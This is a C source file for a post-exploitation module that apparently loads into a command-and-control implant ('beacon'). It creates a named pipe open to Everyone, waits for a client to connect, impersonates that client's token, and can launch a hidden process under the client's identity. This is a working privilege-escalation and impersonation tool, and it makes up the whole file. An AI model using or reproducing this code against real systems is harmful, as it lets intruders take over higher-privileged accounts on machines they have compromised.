/*
 * bof-namedpipeimpersonate <pipename> [timeout_ms] [command]
 *
 * Create a named pipe, wait for a client, impersonate it and report the
 * identity.  If a command is supplied it is started with the client's token.
 *
 * A permissive DACL (Authenticated Users / Everyone) is applied so a remote
 * or lower-privileged client can connect.  The pipe name is normalised to
 * \\.\pipe\<name>.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "tokenhelpers.h"

static void make_pipe_path(const char *name, char *out, int outsz)
{
    if (!name || !name[0]) {
        bof_snprintf(out, outsz, "\\\\.\\pipe\\bof_%lu",
                     (unsigned long)KERNEL32$GetCurrentProcessId());
        return;
    }
    if (bof_strncmp(name, "\\\\.\\pipe\\", 9) == 0 ||
        bof_strncmp(name, "\\\\?\\pipe\\", 9) == 0) {
        bof_strncpy(out, name, outsz);
        return;
    }
    bof_snprintf(out, outsz, "\\\\.\\pipe\\%s", name);
}

static int start_with_token(HANDLE imp, const char *cmd)
{
    HANDLE primary = NULL;
    STARTUPINFOA si;
    STARTUPINFOW sw;
    PROCESS_INFORMATION pi;
    char cmdline[2048];

    bof_strncpy(cmdline, cmd, sizeof(cmdline));
    bof_memzero(&si, sizeof(si));
    bof_memzero(&sw, sizeof(sw));
    bof_memzero(&pi, sizeof(pi));
    si.cb = sizeof(si);
    sw.cb = sizeof(sw);
    sw.dwFlags = STARTF_USESHOWWINDOW;
    sw.wShowWindow = SW_HIDE;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    if (ADVAPI32$DuplicateTokenEx(imp, MAXIMUM_ALLOWED, NULL,
                                  SecurityImpersonation, TokenPrimary,
                                  &primary)) {
        if (ADVAPI32$CreateProcessAsUserA(primary, NULL, cmdline, NULL, NULL,
                                          FALSE, CREATE_NEW_CONSOLE, NULL,
                                          NULL, &si, &pi)) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] PID %lu started as the client\n",
                         (unsigned long)pi.dwProcessId);
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
            KERNEL32$CloseHandle(primary);
            return 0;
        }
        bof_error_win32("CreateProcessAsUser", KERNEL32$GetLastError(),
                        "falling back to CreateProcessWithTokenW");
        KERNEL32$CloseHandle(primary);
    }

    {
        wchar_t wcmd[2048];
        bof_a2w(cmdline, wcmd, 2048);
        if (ADVAPI32$CreateProcessWithTokenW(imp, 1, NULL, wcmd,
                                             CREATE_NEW_CONSOLE, NULL, NULL,
                                             &sw, &pi)) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] PID %lu started as the client\n",
                         (unsigned long)pi.dwProcessId);
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
            return 0;
        }
    }
    bof_error_win32("CreateProcessWithTokenW", KERNEL32$GetLastError(),
                    "SeImpersonatePrivilege is required");
    return -1;
}

/* Returns 1 when a client connected, 0 on timeout, -1 on error. */
static int wait_for_client(HANDLE pipe, DWORD timeout)
{
    OVERLAPPED ov;
    HANDLE ev;
    DWORD got = 0;
    int rc = -1;

    ev = KERNEL32$CreateEventA(NULL, TRUE, FALSE, NULL);
    if (!ev) return -1;
    bof_memzero(&ov, sizeof(ov));
    ov.hEvent = ev;

    if (KERNEL32$ConnectNamedPipe(pipe, &ov)) {
        rc = 1;
    } else {
        DWORD err = KERNEL32$GetLastError();
        if (err == ERROR_PIPE_CONNECTED) {
            rc = 1;
        } else if (err == ERROR_IO_PENDING) {
            DWORD w = KERNEL32$WaitForSingleObject(ev, timeout);
            if (w == WAIT_OBJECT_0) {
                if (KERNEL32$GetOverlappedResult(pipe, &ov, &got, FALSE))
                    rc = 1;
                else
                    rc = -1;
            } else if (w == WAIT_TIMEOUT) {
                rc = 0;
            } else {
                rc = -1;
            }
        } else {
            bof_error_win32("ConnectNamedPipe", err,
                            "the pipe could not accept a client");
            rc = -1;
        }
    }
    KERNEL32$CloseHandle(ev);
    return rc;
}

void go(char *args, int alen)
{
    datap parser;
    char *name = NULL;
    int nlen = 0, timeout = 30000;
    char *cmd = NULL;
    int clen = 0;
    char path[512];
    HANDLE pipe;
    PSECURITY_DESCRIPTOR psd = NULL;
    SECURITY_ATTRIBUTES sa;
    ULONG sdlen = 0;
    int rc;

    BeaconDataParse(&parser, args, alen);
    name = BeaconDataExtract(&parser, &nlen);
    timeout = BeaconDataInt(&parser);
    cmd = BeaconDataExtract(&parser, &clen);
    if (timeout <= 0) timeout = 30000;
    if (timeout > 600000) timeout = 600000;

    make_pipe_path(name, path, sizeof(path));

    bof_memzero(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = FALSE;
    if (ADVAPI32$ConvertStringSecurityDescriptorToSecurityDescriptorA(
            "D:(A;;GA;;;AU)(A;;GA;;;WD)", SDDL_REVISION_1, &psd, &sdlen)) {
        sa.lpSecurityDescriptor = psd;
    }

    pipe = KERNEL32$CreateNamedPipeA(path,
             PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
             PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT,
             1, 4096, 4096, 0, &sa);
    if (psd) KERNEL32$LocalFree(psd);
    if (pipe == INVALID_HANDLE_VALUE) {
        bof_error_win32("CreateNamedPipe", KERNEL32$GetLastError(),
                        "the pipe name may already be in use");
        bof_error_context("pipe", path);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ Named pipe impersonation ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] listening on %s (timeout %dms)\n",
                 path, timeout);

    rc = wait_for_client(pipe, (DWORD)timeout);
    if (rc == 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] no client connected before the timeout\n");
    } else if (rc == 1) {
        if (!ADVAPI32$ImpersonateNamedPipeClient(pipe)) {
            bof_error_win32("ImpersonateNamedPipeClient",
                            KERNEL32$GetLastError(),
                            "the client connected but its token is not impersonatable");
        } else {
            HANDLE tok = NULL;
            char line[1024];
            if (ADVAPI32$OpenThreadToken(KERNEL32$GetCurrentThread(),
                                         TOKEN_QUERY | TOKEN_DUPLICATE,
                                         FALSE, &tok)) {
                bof_token_line(tok, line, sizeof(line));
                BeaconPrintf(CALLBACK_OUTPUT, "[+] client identity: %s\n", line);
            } else {
                bof_error_win32("OpenThreadToken", KERNEL32$GetLastError(),
                                "impersonation succeeded but the token is unreadable");
            }
            if (cmd && cmd[0]) {
                if (tok) start_with_token(tok, cmd);
                else bof_error_text("named pipe exec",
                                    "no client token available for CreateProcessAsUser");
            }
            if (tok) KERNEL32$CloseHandle(tok);
            if (!ADVAPI32$RevertToSelf())
                bof_error_win32("RevertToSelf", KERNEL32$GetLastError(),
                                "the thread may still be impersonating the client");
            else
                BeaconPrintf(CALLBACK_OUTPUT, "[*] reverted to the original identity\n");
        }
    }
    KERNEL32$DisconnectNamedPipe(pipe);
    KERNEL32$CloseHandle(pipe);
}
